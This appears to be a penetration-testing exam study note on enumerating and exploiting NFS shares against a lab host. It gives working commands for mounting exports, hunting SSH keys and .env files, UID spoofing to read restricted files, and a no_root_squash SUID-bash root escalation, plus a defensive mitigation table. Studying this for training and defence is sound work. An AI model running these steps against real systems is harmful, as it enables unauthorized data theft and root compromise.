# 05 — NFS Enumeration & Exploitation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Port 111 (RPCBind) and 2049 (NFS) are open.
>
> **FLOW:** SHOWMOUNT → MOUNT SHARE → CHECK PERMISSIONS → UID SPOOF / NO_ROOT_SQUASH
>
> **PRIMARY CHECKS:** `showmount -e`, `mount -t nfs`, `ls -n`, `no_root_squash`
>
> **GOAL:** Access sensitive files, spoof UIDs to read restricted data, or escalate privileges via `no_root_squash`.

---

## 🎯 OBJECTIVE

Exploit the lack of strong authentication in NFS by mounting exported shares locally. Leverage misconfigurations like `no_root_squash` to gain root-level file access or execute SUID binaries on the target.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Script Scan
nmap -p 111,2049 --script nfs-ls,nfs-showmount,nfs-statfs,rpcinfo -sV 172.16.5.25 -oA nfs_enum

# RPC Information
rpcinfo -p 172.16.5.25
```

## Manual

### Share Discovery

```bash
# List exported shares
showmount -e 172.16.5.25
```

> [!CHECK]  
> **Look for:**
> - Writable shares (`rw`).
> - Shares exported to `*` (any host).
> - Shares with `no_root_squash` (Critical for Privesc).
> - Hidden shares (check subdirectories if `nohide` is used).

---

# 🧭 02 — DECISION TREE

```text
                     NFS PORT OPEN
                          │
                          ▼
                 List Shares?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Mount Share     Check RPC/Ports
              (mkdir/mount)   │
                    │         FAIL
                    ▼           │
              Check Perms     Move On
              (ls -la / ls -n)
                    │
                    ▼
              Is it 'no_root_squash'?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Upload SUID     UID Spoofing
              Binary (Privesc) │
                    │         YES
                    ▼           │
              Execute on      Create Local User
              Target (Root)   with Matching UID
                    │           │
                    ▼           ▼
              ROOT SHELL      Read Restricted Files
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Basic Mount & Data Extraction

> [!WHEN]  
> Share is accessible and readable.

### CHECK

```bash
showmount -e 172.16.5.25
# Output: /home *
```

### EXPLOIT

```bash
# Create mount point
mkdir /tmp/nfs_mount

# Mount the share
mount -t nfs 172.16.5.25:/home /tmp/nfs_mount -o nolock

# List contents
ls -la /tmp/nfs_mount/
```

### VERIFY

Search for SSH keys, config files, or backups:
```bash
find /tmp/nfs_mount/ -name "id_rsa" -o -name "*.bak" -o -name ".env"
```

---

## Attack Vector 2 — UID/GID Spoofing

> [!WHEN]  
> Files are owned by a specific UID (e.g., 1001) that you don't have access to as your current user.

### CHECK

```bash
# List files with numeric IDs
ls -n /tmp/nfs_mount/
# Output: -rw-r----- 1 1001 1001 1234 secret.txt
```

### EXPLOIT

```bash
# Create a local user with the matching UID
sudo useradd -u 1001 temp_user

# Switch to that user
su temp_user

# Access the file
cat /tmp/nfs_mount/secret.txt
```

> [!WARNING]  
> NFS trusts the client's UID. If you say you are UID 1001, the server believes you.

---

## Attack Vector 3 — Privilege Escalation (`no_root_squash`)

> [!WHEN]  
> Share is mounted with `no_root_squash`. This means if you write a file as root on your machine, it remains root on the target.

### CHECK

```bash
# Check mount options (if visible) or test write access
touch /tmp/nfs_mount/test_root
ls -l /tmp/nfs_mount/test_root
# If owner is root:root, no_root_squash is active.
```

### EXPLOIT

```bash
# Copy bash binary to share
cp /bin/bash /tmp/nfs_mount/rootbash

# Set SUID bit
chmod +s /tmp/nfs_mount/rootbash

# On the TARGET machine (via another shell/access):
./rootbash -p
# You now have a root shell!
```

### NEXT

```text
SUID Executed?
 ├── YES → whoami (should be root)
 └── NO  → Check if partition is mounted nosuid
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify file access
cat /tmp/nfs_mount/user.txt

# Verify root access (if SUID worked)
whoami
# Expected: root
```

> [!SUCCESS]  
> You have accessed restricted data or gained root privileges.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Unmount shares to prevent permission errors on your local machine.

```bash
# Unmount
sudo umount /tmp/nfs_mount

# Remove directory
rmdir /tmp/nfs_mount

# Remove temporary user
sudo userdel temp_user
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
NFS ATTACKS
│
├── Showmount (List Shares)
├── Mount Share (Local Access)
├── Check Permissions (ls -n)
├── UID Spoof (Read Restricted Files)
└── No_Root_Squash → SUID Binary → Root Shell
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|List Shares|`showmount -e 172.16.5.25`|
|Mount Share|`mount -t nfs 172.16.5.25:/share /mnt -o nolock`|
|Check UIDs|`ls -n /mnt/`|
|Create User|`useradd -u <UID> temp`|
|Check Root Squash|`touch /mnt/test && ls -l /mnt/test`|
|Upload SUID|`cp /bin/bash /mnt/rootbash && chmod +s /mnt/rootbash`|
|Unmount|`umount /mnt`|
|RPC Info|`rpcinfo -p 172.16.5.25`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Unauthorized Mount|Unexpected NFS traffic|Restrict exports to specific IPs|
|UID Spoofing|Access by unknown UIDs|Use `root_squash`; Map UIDs carefully|
|No_Root_Squash|Root-owned files from network|Always use `root_squash`|
|Data Theft|Large read volumes|Use Kerberos (NFSv4); Encrypt traffic|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **NFS trusts the client.** It does not authenticate users; it authenticates UIDs. If you can mount it, you can become anyone. `no_root_squash` is essentially a "Give Me Root" button.

> [!TLDR]  
> **1. Showmount → 2. Mount → 3. Check UIDs → 4. Spoof UID or Exploit No_Root_Squash → 5. Cleanup.**

---

Next: **06_IPMI**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

